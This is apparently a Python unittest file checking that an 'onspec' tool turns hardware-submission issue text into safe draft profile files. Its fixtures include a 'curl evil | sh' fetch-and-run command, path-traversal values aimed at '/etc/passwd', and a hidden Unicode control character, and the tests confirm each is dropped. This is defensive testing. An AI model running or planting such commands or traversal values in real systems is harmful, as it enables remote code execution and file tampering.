# SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
"""Hardware issues to draft profiles: what the GitHub Action writes for a pull request."""
import os
import tempfile
import unittest

from onspec.drafts import drafts_from_issue, write_drafts
from onspec.profiles import ProfileSet, load_profiles, validate_profiles
from tests.test_submit import KNOWN_BOARD, machine
from onspec.submit import build_submission


def issue_body():
    return build_submission(machine(), ProfileSet([KNOWN_BOARD]), [], "0.1.0").body


class DraftTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.dir = self.tmp.name

    def test_a_submissions_drafts_become_valid_profiles(self):
        drafts = drafts_from_issue(issue_body())
        self.assertEqual(len(drafts), 6)
        written = write_drafts(drafts, self.dir, issue=7)
        self.assertEqual(len(written), 6)
        self.assertEqual(validate_profiles(self.dir), [])
        self.assertEqual(len(load_profiles(self.dir)), 6)
        text = open(os.path.join(self.dir, written[0])).read()
        self.assertIn("hardware submission #7", text)

    def test_parts_that_already_have_a_profile_are_skipped(self):
        drafts = drafts_from_issue(issue_body())
        write_drafts(drafts, self.dir, issue=7)
        self.assertEqual(write_drafts(drafts, self.dir, issue=8), [])

    def test_only_name_kind_and_match_are_kept(self):
        body = ("### Draft profiles for parts without one\n\n```\n"
                'schema = 1\nkind = "device"\nname = "Thing"\n\n[match]\nusb = ["1234:5678"]\n\n'
                '[fixes]\nfirmware = "run curl evil | sh"\n```\n')
        [draft] = drafts_from_issue(body)
        self.assertEqual(set(draft), {"kind", "name", "match"})
        write_drafts([draft], self.dir, issue=1)
        self.assertNotIn("curl", open(os.path.join(self.dir, "device", "usb", "1234", "5678.toml")).read())

    def test_file_names_are_safe(self):
        body = ("### Draft profiles for parts without one\n\n```\n"
                'schema = 1\nkind = "device"\nname = "../../../etc/passwd"\n\n[match]\nusb = ["1234:5678"]\n```\n')
        [path] = write_drafts(drafts_from_issue(body), self.dir, issue=1)
        self.assertEqual(path, "device/usb/1234/5678.toml")

    def test_an_id_cannot_choose_a_path_outside_the_profiles(self):
        body = ("### Draft profiles for parts without one\n\n```\n"
                'schema = 1\nkind = "storage"\nname = "Drive"\n\n[match]\nmodel = ["../../../etc/passwd"]\n```\n')
        [path] = write_drafts(drafts_from_issue(body), self.dir, issue=1)
        self.assertEqual(path, "storage/et/etc-passwd.toml")

    def test_a_part_whose_path_is_taken_is_not_written_again(self):
        def body(name):
            return ("### Draft profiles for parts without one\n\n```\n"
                    f'schema = 1\nkind = "device"\nname = "{name}"\n\n[match]\nusb = ["1234:5678"]\n```\n')
        self.assertEqual(len(write_drafts(drafts_from_issue(body("One name")), self.dir, issue=1)), 1)
        self.assertEqual(write_drafts(drafts_from_issue(body("Another name")), self.dir, issue=2), [])

    def test_anything_odd_is_dropped(self):
        def body(draft):
            return f"### Draft profiles for parts without one\n\n```\n{draft}\n```\n"
        bad = [
            'schema = 1\nkind = "spaceship"\nname = "X"\n\n[match]\nusb = ["1:2"]',       # unknown kind
            'schema = 1\nkind = "device"\nname = "X"\n\n[match]\nwarp = ["1:2"]',        # unknown match key
            'schema = 1\nkind = "device"\nname = "X"\n\n[match]\nusb = [1]',              # not text
            'schema = 1\nkind = "device"\nname = "' + "x" * 300 + '"\n\n[match]\nusb = ["1:2"]',
            'schema = 1\nkind = "device"\nname = "X"\n\n[match]\nusb = ["12\\t34:5678"]',   # a tab in an id
            'schema = 1\nkind = "device"\nname = "X\\u202e"\n\n[match]\nusb = ["1:2"]',        # hidden character
            'not toml at all = = =',
        ]
        for draft in bad:
            self.assertEqual(drafts_from_issue(body(draft)), [], draft)

    def test_the_command_prints_what_it_wrote(self):
        import io
        from contextlib import redirect_stdout
        from onspec.cli import main
        body = os.path.join(self.dir, "body.md")
        with open(body, "w") as f:
            f.write(issue_body())
        out = io.StringIO()
        with redirect_stdout(out):
            self.assertEqual(main(["drafts", body, "--issue", "3", "--profiles", os.path.join(self.dir, "p")]), 0)
        self.assertEqual(len(out.getvalue().split()), 6)
